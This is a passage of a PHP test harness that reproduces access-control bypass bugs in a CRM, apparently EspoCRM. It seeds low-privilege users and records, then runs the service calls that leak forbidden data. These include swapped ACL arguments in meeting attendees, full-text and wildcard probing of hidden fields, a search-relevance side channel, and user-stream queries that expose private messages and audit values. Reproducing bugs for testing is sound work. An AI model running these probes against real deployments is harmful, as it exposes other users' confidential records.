    /** @var ?User $reloadedPortalUserA */
    $reloadedPortalUserA = $em->getRDBRepositoryByClass(User::class)->getById($portalUserA->getId());
    $portalCanReadTargetCaseAfter = $reloadedPortalUserA !== null
        && $aclManagerProvider->get($reloadedPortalUserA)->checkEntityRead($reloadedPortalUserA, $targetSecretCase);

    $sanityOk = !$portalCanReadTargetCaseBefore
        && !$lowCanReadSecretOpp
        && !$lowCanEditAccountTeams
        && !$lowCanReadSecretEmailNote
        && $cleanMergeOk;

    $anyAclBypass = $portalLinkedToTarget
        || $portalCanReadTargetCaseAfter
        || $adminTeamLinkedToTarget
        || $secretOppReparentedToTarget
        || $secretEmailNoteReparented;

    if (!$sanityOk) {
        $status = 'ERROR';
    } elseif ($anyAclBypass) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_32_ID,
        'status' => $status,
        'expected' => 'Clean Account merge transfers authorized Contact (positive control), while 4 independent '
            . 'merges must NOT link Source Portal User to Target Account (cross-tenant read), attach edit=no '
            . 'AdminTeam, reparent unreadable Opportunity, or bulk-reparent unreadable EmailReceived Note.',
        'actual' => sprintf(
            'sanityOk=%s (cleanMerge=%s, portalReadBefore=%s, canReadOpp=%s, canEditTeams=%s, canReadEmailNote=%s); '
            . 'pair1Portal[forb=%s, linked=%s, crossCaseRead=%s], '
            . 'pair2Team[forb=%s, linked=%s], pair3Opp[forb=%s, reparented=%s], '
            . 'pair4Note[forb=%s, emailNoteReparented=%s].',
            $sanityOk ? 'YES' : 'NO',
            $cleanMergeOk ? 'YES' : 'NO',
            $portalCanReadTargetCaseBefore ? 'YES' : 'NO',
            $lowCanReadSecretOpp ? 'YES' : 'NO',
            $lowCanEditAccountTeams ? 'YES' : 'NO',
            $lowCanReadSecretEmailNote ? 'YES' : 'NO',
            $portalMergeForbidden ? 'YES' : 'NO',
            $portalLinkedToTarget ? 'YES' : 'NO',
            $portalCanReadTargetCaseAfter ? 'YES' : 'NO',
            $teamMergeForbidden ? 'YES' : 'NO',
            $adminTeamLinkedToTarget ? 'YES' : 'NO',
            $oppMergeForbidden ? 'YES' : 'NO',
            $secretOppReparentedToTarget ? 'YES' : 'NO',
            $noteMergeForbidden ? 'YES' : 'NO',
            $secretEmailNoteReparented ? 'YES' : 'NO',
        ),
        'evidence' => [
            'lowUserId' => $lowUser->getId(),
            'cleanMergeOk' => $cleanMergeOk,
            'portalCanReadTargetCaseBefore' => $portalCanReadTargetCaseBefore,
            'lowCanReadSecretOpp' => $lowCanReadSecretOpp,
            'lowCanEditAccountTeams' => $lowCanEditAccountTeams,
            'lowCanReadSecretEmailNote' => $lowCanReadSecretEmailNote,
            'portalMergeForbidden' => $portalMergeForbidden,
            'teamMergeForbidden' => $teamMergeForbidden,
            'oppMergeForbidden' => $oppMergeForbidden,
            'noteMergeForbidden' => $noteMergeForbidden,
            'portalLinkedToTarget' => $portalLinkedToTarget,
            'portalCanReadTargetCaseAfter' => $portalCanReadTargetCaseAfter,
            'adminTeamLinkedToTarget' => $adminTeamLinkedToTarget,
            'secretOppReparentedToTarget' => $secretOppReparentedToTarget,
            'secretEmailNoteReparented' => $secretEmailNoteReparented,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-33: `Modules\Crm\Tools\Meeting\Service::getAttendees()` calls `$this->acl->checkField($item, $entityType)`
 * with swapped arguments (field first, scope second), completely bypassing field-level `read=no` ACL on
 * `contacts`, `leads`, and `users` for both `Meeting` and `Call`.
 *
 * @return array<string, mixed>
 */
function runBug33MeetingCallGetAttendeesSwappedAclArgs(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_33_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $attendeeUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug33_att_user', 'Bug33Att!123', []);
    $attendeeContact = $em->createEntity(Contact::ENTITY_TYPE, [
        'firstName' => 'Bug33',
        'lastName' => 'ForbiddenContact',
    ]);
    $attendeeLead = $em->createEntity(Lead::ENTITY_TYPE, [
        'firstName' => 'Bug33',
        'lastName' => 'ForbiddenLead',
    ]);

    $nowTs = time();
    $meeting = $em->createEntity(Meeting::ENTITY_TYPE, [
        'name' => 'BUG33 Attendees Meeting',
        'status' => Meeting::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'usersIds' => [$attendeeUser->getId()],
        'contactsIds' => [$attendeeContact->getId()],
        'leadsIds' => [$attendeeLead->getId()],
    ]);

    $call = $em->createEntity(Call::ENTITY_TYPE, [
        'name' => 'BUG33 Attendees Call',
        'status' => Call::STATUS_PLANNED,
        'dateStart' => gmdate('Y-m-d H:i:s', $nowTs + 3600),
        'dateEnd' => gmdate('Y-m-d H:i:s', $nowTs + 7200),
        'usersIds' => [$attendeeUser->getId()],
        'contactsIds' => [$attendeeContact->getId()],
        'leadsIds' => [$attendeeLead->getId()],
    ]);

    $viewerName = 'repro_bug33_viewer';
    $viewerPass = 'Bug33Viewer!123';
    reproCreateRegularUserWithRole($setupApp, $viewerName, $viewerPass, [
        Meeting::ENTITY_TYPE => ['read' => 'all'],
        Call::ENTITY_TYPE => ['read' => 'all'],
        Contact::ENTITY_TYPE => ['read' => 'all'],
        Lead::ENTITY_TYPE => ['read' => 'all'],
        User::ENTITY_TYPE => ['read' => 'all'],
    ], [
        Role::FIELD_FIELD_DATA => (object) [
            Meeting::ENTITY_TYPE => (object) [
                'contacts' => (object) ['read' => 'no', 'edit' => 'no'],
                'leads' => (object) ['read' => 'no', 'edit' => 'no'],
                'users' => (object) ['read' => 'yes', 'edit' => 'no'],
            ],
            Call::ENTITY_TYPE => (object) [
                'contacts' => (object) ['read' => 'no', 'edit' => 'no'],
                'leads' => (object) ['read' => 'no', 'edit' => 'no'],
                'users' => (object) ['read' => 'yes', 'edit' => 'no'],
            ],
        ],
    ]);

    $viewerApp = reproBootAuthenticatedApp($applicationParams, $viewerName, $viewerPass);
    /** @var Acl $viewerAcl */
    $viewerAcl = $viewerApp->getContainer()->getByClass(Acl::class);

    $aclSanityOk = !$viewerAcl->checkField(Meeting::ENTITY_TYPE, 'contacts')
        && !$viewerAcl->checkField(Meeting::ENTITY_TYPE, 'leads')
        && $viewerAcl->checkField(Meeting::ENTITY_TYPE, 'users')
        && !$viewerAcl->checkField(Call::ENTITY_TYPE, 'contacts')
        && !$viewerAcl->checkField(Call::ENTITY_TYPE, 'leads')
        && $viewerAcl->checkField(Call::ENTITY_TYPE, 'users');

    /** @var MeetingService $meetingService */
    $meetingService = $viewerApp->getInjectableFactory()->create(MeetingService::class);

    $meetingAttendees = $meetingService->getAttendees(Meeting::ENTITY_TYPE, $meeting->getId());
    $meetingIds = [];
    foreach ($meetingAttendees->getCollection() as $e) {
        $meetingIds[] = $e->getId();
    }

    $callAttendees = $meetingService->getAttendees(Call::ENTITY_TYPE, $call->getId());
    $callIds = [];
    foreach ($callAttendees->getCollection() as $e) {
        $callIds[] = $e->getId();
    }

    $mtgUserControl = in_array($attendeeUser->getId(), $meetingIds, true);
    $mtgLeakedContact = in_array($attendeeContact->getId(), $meetingIds, true);
    $mtgLeakedLead = in_array($attendeeLead->getId(), $meetingIds, true);

    $callUserControl = in_array($attendeeUser->getId(), $callIds, true);
    $callLeakedContact = in_array($attendeeContact->getId(), $callIds, true);
    $callLeakedLead = in_array($attendeeLead->getId(), $callIds, true);

    $controlsOk = $aclSanityOk && $mtgUserControl && $callUserControl;
    $anyLeak = $mtgLeakedContact || $mtgLeakedLead || $callLeakedContact || $callLeakedLead;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyLeak) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_33_ID,
        'status' => $status,
        'expected' => 'Meeting and Call getAttendees() must return readable `users` attendee (positive control) '
            . 'while hiding `contacts` and `leads` when field ACL sets read=no.',
        'actual' => sprintf(
            'aclSanity=%s; Meeting[userCtrl=%s, contactLeaked=%s, leadLeaked=%s]; '
            . 'Call[userCtrl=%s, contactLeaked=%s, leadLeaked=%s].',
            $aclSanityOk ? 'YES' : 'NO',
            $mtgUserControl ? 'YES' : 'NO',
            $mtgLeakedContact ? 'YES' : 'NO',
            $mtgLeakedLead ? 'YES' : 'NO',
            $callUserControl ? 'YES' : 'NO',
            $callLeakedContact ? 'YES' : 'NO',
            $callLeakedLead ? 'YES' : 'NO',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'mtgUserControl' => $mtgUserControl,
            'mtgLeakedContact' => $mtgLeakedContact,
            'mtgLeakedLead' => $mtgLeakedLead,
            'callUserControl' => $callUserControl,
            'callLeakedContact' => $callLeakedContact,
            'callLeakedLead' => $callLeakedLead,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-34: `Core\Select\Text\Applier`, `FullTextSearch\DefaultDataComposer`, and
 * `Tools\GlobalSearch\Service` only apply `accessFilterAttributeList()` to LIKE columns —
 * InnoDB `MATCH(...)` full-text search still matches `read=no` columns (`Case.description`),
 * enabling keyword & prefix-wildcard probing of forbidden fields.
 *
 * @return array<string, mixed>
 */
function runBug34FullTextAndGlobalSearchBypassFieldReadAcl(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_34_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $secretToken = 'ZxQ9SecretVault7741';
    $secretPrefix = 'ZxQ9SecretVault*';
    $publicToken = 'QwR8VisibleName3321';
    $oraclePrefix = 'Bug34Ord7712';

    $secretCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG34 Standard Support Ticket Alpha',
        'description' => "Confidential notes containing {$secretToken} inside forbidden field.",
    ]);
    // Place $publicToken at the START of `name` so both full-text MATCH() and prefix-only LIKE fallback match it.
    $publicCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => "{$publicToken} BUG34 Public Ticket",
        'description' => 'Routine public details.',
    ]);
    // Vector 4 relevance-ordering oracle pair: BOTH names start with $oraclePrefix so even a LIKE fallback
    // returns both rows; if GlobalSearch\Service.php:197 still scores MATCH(name, description) AS relevance,
    // repeated $oraclePrefix inside read=no `description` boosts Zulu ahead of Alpha (breaking alphabetical tie-break).
    $oracleCaseAlpha = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => "{$oraclePrefix} Alpha",
        'description' => 'Routine neutral summary without repeated keywords anywhere in body.',
    ]);
    $oracleCaseZulu = $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => "{$oraclePrefix} Zulu",
        'description' => "{$oraclePrefix} {$oraclePrefix} {$oraclePrefix} {$oraclePrefix} {$oraclePrefix} {$oraclePrefix}",
    ]);
    $em->createEntity(CaseObj::ENTITY_TYPE, [
        'name' => 'BUG34 Unrelated Ticket Gamma',
        'description' => 'Nothing matching here.',
    ]);

    $searcherName = 'repro_bug34_searcher';
    $searcherPass = 'Bug34Search!123';
    reproCreateRegularUserWithRole($setupApp, $searcherName, $searcherPass, [
        CaseObj::ENTITY_TYPE => ['read' => 'all'],
    ], [
        Role::FIELD_FIELD_DATA => (object) [
            CaseObj::ENTITY_TYPE => (object) [
                'description' => (object) ['read' => 'no', 'edit' => 'no'],
            ],
        ],
    ]);

    $restoreCfg = reproSetTempConfig($setupApp, [
        'fullTextSearchDisabled' => false,
        'globalSearchEntityList' => [CaseObj::ENTITY_TYPE],
    ]);

    try {
        $searcherApp = reproBootAuthenticatedApp($applicationParams, $searcherName, $searcherPass);
        /** @var Acl $searcherAcl */
        $searcherAcl = $searcherApp->getContainer()->getByClass(Acl::class);
        $aclSanityOk = !$searcherAcl->checkField(CaseObj::ENTITY_TYPE, 'description')
            && $searcherAcl->checkField(CaseObj::ENTITY_TYPE, 'name');

        $caseService = $searcherApp->getContainer()->getByClass(ServiceContainer::class)->get(CaseObj::ENTITY_TYPE);
        /** @var GlobalSearchService $globalSearchService */
        $globalSearchService = $searcherApp->getInjectableFactory()->create(GlobalSearchService::class);

        $collectIds = static function (iterable $collection): array {
            $ids = [];
            foreach ($collection as $entity) {
                if (is_object($entity) && method_exists($entity, 'getId')) {
                    $ids[] = (string) $entity->getId();
                }
            }

            return $ids;
        };

        // Positive controls: searching public token in readable `name` must match $publicCase.
        $posTextIds = $collectIds(
            $caseService->find(SearchParams::create()->withTextFilter($publicToken))->getCollection()
        );
        $posGlobalIds = $collectIds(
            $globalSearchService->find($publicToken, 0, 20)->getCollection()
        );
        $posTextFound = in_array($publicCase->getId(), $posTextIds, true);
        $posGlobalFound = in_array($publicCase->getId(), $posGlobalIds, true);

        // Vector 1: Standard textFilter (natural language FT) against forbidden Case.description.
        $vec1Ids = $collectIds(
            $caseService->find(SearchParams::create()->withTextFilter($secretToken))->getCollection()
        );
        $vec1Leaked = in_array($secretCase->getId(), $vec1Ids, true);

        // Vector 2: Forced full-text boolean prefix wildcard (`ft:ZxQ9SecretVault*`).
        $vec2Ids = $collectIds(
            $caseService->find(SearchParams::create()->withTextFilter('ft:' . $secretPrefix))->getCollection()
        );
        $vec2Leaked = in_array($secretCase->getId(), $vec2Ids, true);

        // Vector 3: GlobalSearch::find() against forbidden Case.description.
        $vec3Ids = $collectIds(
            $globalSearchService->find($secretToken, 0, 20)->getCollection()
        );
        $vec3Leaked = in_array($secretCase->getId(), $vec3Ids, true);

        // Vector 4: GlobalSearch::find() relevance-ordering side-channel on shared readable prefix.
        $vec4Ids = $collectIds(
            $globalSearchService->find($oraclePrefix, 0, 20)->getCollection()
        );
        $vec4AlphaIdx = array_search($oracleCaseAlpha->getId(), $vec4Ids, true);
        $vec4ZuluIdx = array_search($oracleCaseZulu->getId(), $vec4Ids, true);
        $vec4ControlFound = $vec4AlphaIdx !== false && $vec4ZuluIdx !== false;
        $vec4RelevanceOracleLeaked = $vec4ControlFound && ($vec4ZuluIdx < $vec4AlphaIdx);
    } finally {
        $restoreCfg();
    }

    $controlsOk = $aclSanityOk && $posTextFound && $posGlobalFound && $vec4ControlFound;
    $anyLeak = $vec1Leaked || $vec2Leaked || $vec3Leaked || $vec4RelevanceOracleLeaked;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyLeak) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_34_ID,
        'status' => $status,
        'expected' => 'Searching readable Case.name succeeds in textFilter and GlobalSearch (positive controls), '
            . 'searching a secret token stored ONLY in read=no Case.description returns 0 matches across '
            . 'textFilter, ft: wildcard, and GlobalSearch, and GlobalSearch relevance ordering must NOT boost '
            . 'Zulu ahead of Alpha via forbidden Case.description tokens.',
        'actual' => sprintf(
            'controls(aclSanity=%s, posText=%s, posGlobal=%s, vec4Pair=%s); '
            . 'leaks[textFilter=%s, ftWildcard=%s, globalSearch=%s, relevanceBoost=%s(alphaIdx=%s, zuluIdx=%s)].',
            $aclSanityOk ? 'YES' : 'NO',
            $posTextFound ? 'YES' : 'NO',
            $posGlobalFound ? 'YES' : 'NO',
            $vec4ControlFound ? 'YES' : 'NO',
            $vec1Leaked ? 'YES' : 'NO',
            $vec2Leaked ? 'YES' : 'NO',
            $vec3Leaked ? 'YES' : 'NO',
            $vec4RelevanceOracleLeaked ? 'YES' : 'NO',
            $vec4AlphaIdx === false ? 'none' : (string) $vec4AlphaIdx,
            $vec4ZuluIdx === false ? 'none' : (string) $vec4ZuluIdx,
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'posTextFound' => $posTextFound,
            'posGlobalFound' => $posGlobalFound,
            'vec4ControlFound' => $vec4ControlFound,
            'vec1TextFilterLeaked' => $vec1Leaked,
            'vec2FtWildcardLeaked' => $vec2Leaked,
            'vec3GlobalSearchLeaked' => $vec3Leaked,
            'vec4RelevanceOracleLeaked' => $vec4RelevanceOracleLeaked,
            'vec4AlphaIdx' => $vec4AlphaIdx,
            'vec4ZuluIdx' => $vec4ZuluIdx,
            'secretCaseId' => $secretCase->getId(),
            'publicCaseId' => $publicCase->getId(),
            'oracleCaseAlphaId' => $oracleCaseAlpha->getId(),
            'oracleCaseZuluId' => $oracleCaseZulu->getId(),
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-35: `Tools\Stream\UserRecordService::find()` and `findOwn()` evaluate queries and
 * `noteAccessControl->apply($e, $user)` under the TARGET user's identity rather than the
 * CALLER (`$this->user`), and `findOwn()` applies zero parent/target/internal ACL filters —
 * leaking private DMs, non-member team posts, `read=no` record streams, and `read=no` field audits.
 *
 * @return array<string, mixed>
 */
function runBug35UserStreamCrossUserAndOwnAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_35_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var StreamService $streamService */
    $streamService = $setupApp->getInjectableFactory()->create(StreamService::class);

    $secretTeam = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG35_SECRET_EXEC_TEAM']);

    $targetUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug35_target', 'Bug35Target!123', [
        Account::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all', 'stream' => 'all'],
        Opportunity::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all', 'stream' => 'all'],
    ]);
    $targetUser->set('teamsIds', [$secretTeam->getId()]);
    $em->saveEntity($targetUser);

    $thirdUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug35_third', 'Bug35Third!123', []);

    $callerName = 'repro_bug35_caller';
    $callerPass = 'Bug35Caller!123';
    $callerUser = reproCreateRegularUserWithRole($setupApp, $callerName, $callerPass, [
        Account::ENTITY_TYPE => ['create' => 'yes', 'read' => 'all', 'edit' => 'all', 'stream' => 'all'],
        Opportunity::ENTITY_TYPE => ['create' => 'no', 'read' => 'no', 'edit' => 'no', 'stream' => 'no'],
        User::ENTITY_TYPE => ['read' => 'all'],
    ], [
        'userPermission' => 'all',
        Role::FIELD_FIELD_DATA => (object) [
            Account::ENTITY_TYPE => (object) [
                'description' => (object) ['read' => 'no', 'edit' => 'no'],
            ],
        ],
    ]);

    $sharedAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG35 Shared Account',
        'description' => 'BUG35_OLD_DESC',
    ]);
    $secretOpp = $em->createEntity(Opportunity::ENTITY_TYPE, [
        'name' => 'BUG35 Confidential Executive Opportunity',
    ]);

    $streamService->followEntity($secretOpp, $targetUser->getId());
    $streamService->followEntity($sharedAccount, $targetUser->getId());
    $streamService->followEntity($sharedAccount, $callerUser->getId());

    $createdByTarget = [SaveOption::CREATED_BY_ID => $targetUser->getId()];
    $createdByCaller = [SaveOption::CREATED_BY_ID => $callerUser->getId()];

    // 1. Stream post on read=no / stream=no Opportunity created by targetUser.
    $secretOppNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'parentType' => Opportunity::ENTITY_TYPE,
        'parentId' => $secretOpp->getId(),
        'post' => 'BUG35_SECRET_OPP_STREAM_NOTE',
    ], $createdByTarget);

    // 2a. Private inbound direct message (targetType=users) addressed ONLY to targetUser (tests buildPostedToUserQuery).
    $privateDmNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'targetType' => Note::TARGET_USERS,
        'usersIds' => [$targetUser->getId()],
        'post' => 'BUG35_PRIVATE_DM_TO_TARGET',
    ]);

    // 2b. Private outbound direct message authored by targetUser to $thirdUser (tests findOwn & buildPostedByUserQuery).
    $targetOutboundDmNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'targetType' => Note::TARGET_USERS,
        'usersIds' => [$thirdUser->getId()],
        'post' => 'BUG35_TARGET_OUTBOUND_DM',
    ], $createdByTarget);

    // 3a. Private team post authored by targetUser targeting $secretTeam (caller not a member).
    $secretTeamNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'targetType' => Note::TARGET_TEAMS,
        'teamsIds' => [$secretTeam->getId()],
        'post' => 'BUG35_PRIVATE_TEAM_POST',
    ], $createdByTarget);

    // 3b. Private team post authored by someone ELSE (createdById != targetUser) targeting $secretTeam
    // so QueryHelper::buildPostedToTeamsQuery() (which filters createdById != $user->getId()) is exercised directly.
    $otherMemberSecretTeamNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'targetType' => Note::TARGET_TEAMS,
        'teamsIds' => [$secretTeam->getId()],
        'post' => 'BUG35_OTHER_MEMBER_TEAM_POST',
    ]);

    // 4. Audited Update note on readable Account containing read=no `description` was/became values.
    $secretAuditValue = 'BUG35_FORBIDDEN_DESCRIPTION_VALUE';
    $auditNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_UPDATE,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $sharedAccount->getId(),
        'data' => (object) [
            'fields' => ['description'],
            'attributes' => (object) [
                'was' => (object) ['description' => 'BUG35_OLD_DESC'],
                'became' => (object) ['description' => $secretAuditValue],
            ],
        ],
    ], $createdByTarget);

    // 5. Positive control: caller's own post on readable Account.
    $callerOwnPost = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $sharedAccount->getId(),
        'post' => 'BUG35_CALLER_OWN_PUBLIC_POST',
    ], $createdByCaller);

    // 6. Same-user revoked-access notes authored by caller (simulating caller previously creating notes
    // before losing Opportunity read/stream access — both fail canonical Acl\Note\AccessChecker::checkEntityRead(),
    // catching partial fixes that only block cross-user find($otherId) while leaving findOwn($selfId) unfiltered!).
    $callerRevokedOppNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_POST,
        'parentType' => Opportunity::ENTITY_TYPE,
        'parentId' => $secretOpp->getId(),
        'post' => 'BUG35_CALLER_REVOKED_OPP_NOTE',
    ], $createdByCaller);

    $callerRevokedRelatedNote = $em->createEntity(Note::ENTITY_TYPE, [
        'type' => Note::TYPE_CREATE_RELATED,
        'parentType' => Account::ENTITY_TYPE,
        'parentId' => $sharedAccount->getId(),
        'relatedType' => Opportunity::ENTITY_TYPE,
        'relatedId' => $secretOpp->getId(),
    ], $createdByCaller);

    $callerApp = reproBootAuthenticatedApp($applicationParams, $callerName, $callerPass);
    /** @var Acl $callerAcl */
    $callerAcl = $callerApp->getContainer()->getByClass(Acl::class);
    $aclSanityOk = !$callerAcl->checkScope(Opportunity::ENTITY_TYPE, Table::ACTION_READ)
        && !$callerAcl->checkField(Account::ENTITY_TYPE, 'description')
        && !$callerAcl->checkEntityRead($callerRevokedOppNote)
        && !$callerAcl->checkEntityRead($callerRevokedRelatedNote);

    /** @var StreamRecordService $recordStreamSvc */
    $recordStreamSvc = $callerApp->getInjectableFactory()->create(StreamRecordService::class);
    /** @var UserStreamRecordService $userStreamSvc */
    $userStreamSvc = $callerApp->getInjectableFactory()->create(UserStreamRecordService::class);

    $searchParams = SearchParams::create()->withMaxSize(50);

    // Positive control A: Account's own stream redacts `description` for caller.
    $accStream = $recordStreamSvc->find(Account::ENTITY_TYPE, $sharedAccount->getId(), $searchParams);
    $accStreamRedacted = false;
    foreach ($accStream->getCollection() as $n) {
        if ($n->getId() === $auditNote->getId()) {
            $json = json_encode($n->getData(), JSON_THROW_ON_ERROR);
            $accStreamRedacted = !str_contains($json, $secretAuditValue);
        }
    }

    // Positive control B: Caller can read their own user stream & own notes.
    $ownFindIds = [];
    foreach ($userStreamSvc->find($callerUser->getId(), $searchParams)->getCollection() as $n) {
        $ownFindIds[] = $n->getId();
    }
    $ownFindOwnIds = [];
    foreach ($userStreamSvc->findOwn($callerUser->getId(), $searchParams)->getCollection() as $n) {
        $ownFindOwnIds[] = $n->getId();
    }
    $callerSelfOk = in_array($callerOwnPost->getId(), $ownFindIds, true)
        && in_array($callerOwnPost->getId(), $ownFindOwnIds, true);

    // Exploit A: UserRecordService::find($targetId)
    $findThrewForbidden = false;
    $findLeakedOpp = false;
    $findLeakedDm = false;
    $findLeakedOutboundDm = false;
    $findLeakedTeam = false;
    $findLeakedOtherTeam = false;
    $findLeakedAudit = false;
    try {
        $targetFind = $userStreamSvc->find($targetUser->getId(), $searchParams);
        foreach ($targetFind->getCollection() as $n) {
            if ($n->getId() === $secretOppNote->getId()) {
                $findLeakedOpp = true;
            }
            if ($n->getId() === $privateDmNote->getId()) {
                $findLeakedDm = true;
            }
            if ($n->getId() === $targetOutboundDmNote->getId()) {
                $findLeakedOutboundDm = true;
            }
            if ($n->getId() === $secretTeamNote->getId()) {
                $findLeakedTeam = true;
            }
            if ($n->getId() === $otherMemberSecretTeamNote->getId()) {
                $findLeakedOtherTeam = true;
            }
            if ($n->getId() === $auditNote->getId()) {
                $json = json_encode($n->getData(), JSON_THROW_ON_ERROR);
                if (str_contains($json, $secretAuditValue)) {
                    $findLeakedAudit = true;
                }
            }
        }
    } catch (Forbidden) {
        $findThrewForbidden = true;
    }

    // Exploit B: UserRecordService::findOwn($targetId)
    $findOwnThrewForbidden = false;
    $findOwnLeakedOpp = false;
    $findOwnLeakedOutboundDm = false;
    $findOwnLeakedTeam = false;
    $findOwnLeakedAudit = false;
    try {
        $targetFindOwn = $userStreamSvc->findOwn($targetUser->getId(), $searchParams);
        foreach ($targetFindOwn->getCollection() as $n) {
            if ($n->getId() === $secretOppNote->getId()) {
                $findOwnLeakedOpp = true;
            }
            if ($n->getId() === $targetOutboundDmNote->getId()) {
                $findOwnLeakedOutboundDm = true;
            }
            if ($n->getId() === $secretTeamNote->getId()) {
                $findOwnLeakedTeam = true;
            }
            if ($n->getId() === $auditNote->getId()) {
                $json = json_encode($n->getData(), JSON_THROW_ON_ERROR);
                if (str_contains($json, $secretAuditValue)) {
                    $findOwnLeakedAudit = true;
                }
            }
        }
    } catch (Forbidden) {
        $findOwnThrewForbidden = true;
    }

    // Exploit C: Same-user findOwn($callerId) must NOT leak notes whose parent or related Opportunity is read=no.
    $selfFindOwnLeakedOpp = in_array($callerRevokedOppNote->getId(), $ownFindOwnIds, true);
    $selfFindOwnLeakedRelated = in_array($callerRevokedRelatedNote->getId(), $ownFindOwnIds, true);

    $controlsOk = $aclSanityOk && $accStreamRedacted && $callerSelfOk;
    $anyLeak = $findLeakedOpp
        || $findLeakedDm
        || $findLeakedOutboundDm
        || $findLeakedTeam
        || $findLeakedOtherTeam
        || $findLeakedAudit
        || $findOwnLeakedOpp
        || $findOwnLeakedOutboundDm
        || $findOwnLeakedTeam
        || $findOwnLeakedAudit
        || $selfFindOwnLeakedOpp
        || $selfFindOwnLeakedRelated;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyLeak) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_35_ID,
        'status' => $status,
        'expected' => 'Caller reads own readable Account notes and redacted Account stream (positive controls), '
            . 'while UserRecordService::find($targetId), findOwn($targetId), and self findOwn($callerId) must NOT '
            . 'leak read=no Opportunity parent/related notes, private DMs, non-member team posts, or unredacted '
            . 'read=no audit values.',
        'actual' => sprintf(
            'controls(acl=%s, accRedacted=%s, selfStream=%s); '
            . 'find[forbidden=%s, opp=%s, dm=%s, outDm=%s, team=%s, otherTeam=%s, audit=%s]; '
            . 'findOwn[forbidden=%s, opp=%s, outDm=%s, team=%s, audit=%s]; '
            . 'self[findOwnOpp=%s, findOwnRelated=%s].',
            $aclSanityOk ? 'YES' : 'NO',
            $accStreamRedacted ? 'YES' : 'NO',
            $callerSelfOk ? 'YES' : 'NO',
            $findThrewForbidden ? 'YES' : 'NO',
            $findLeakedOpp ? 'YES' : 'NO',
            $findLeakedDm ? 'YES' : 'NO',
            $findLeakedOutboundDm ? 'YES' : 'NO',
            $findLeakedTeam ? 'YES' : 'NO',
            $findLeakedOtherTeam ? 'YES' : 'NO',
            $findLeakedAudit ? 'YES' : 'NO',
            $findOwnThrewForbidden ? 'YES' : 'NO',
            $findOwnLeakedOpp ? 'YES' : 'NO',
            $findOwnLeakedOutboundDm ? 'YES' : 'NO',
            $findOwnLeakedTeam ? 'YES' : 'NO',
            $findOwnLeakedAudit ? 'YES' : 'NO',
            $selfFindOwnLeakedOpp ? 'YES' : 'NO',
            $selfFindOwnLeakedRelated ? 'YES' : 'NO',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'accStreamRedacted' => $accStreamRedacted,
            'callerSelfOk' => $callerSelfOk,
            'findThrewForbidden' => $findThrewForbidden,
            'findLeakedOpp' => $findLeakedOpp,
            'findLeakedDm' => $findLeakedDm,
            'findLeakedOutboundDm' => $findLeakedOutboundDm,
            'findLeakedTeam' => $findLeakedTeam,
            'findLeakedOtherTeam' => $findLeakedOtherTeam,
            'findLeakedAudit' => $findLeakedAudit,
            'findOwnThrewForbidden' => $findOwnThrewForbidden,
            'findOwnLeakedOpp' => $findOwnLeakedOpp,
            'findOwnLeakedOutboundDm' => $findOwnLeakedOutboundDm,
            'findOwnLeakedTeam' => $findOwnLeakedTeam,
            'findOwnLeakedAudit' => $findOwnLeakedAudit,
            'selfFindOwnLeakedOpp' => $selfFindOwnLeakedOpp,
            'selfFindOwnLeakedRelated' => $selfFindOwnLeakedRelated,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-36: `Tools\Stream\GlobalRecordService::find()` never applies `Helper::getIgnoreScopeList()`
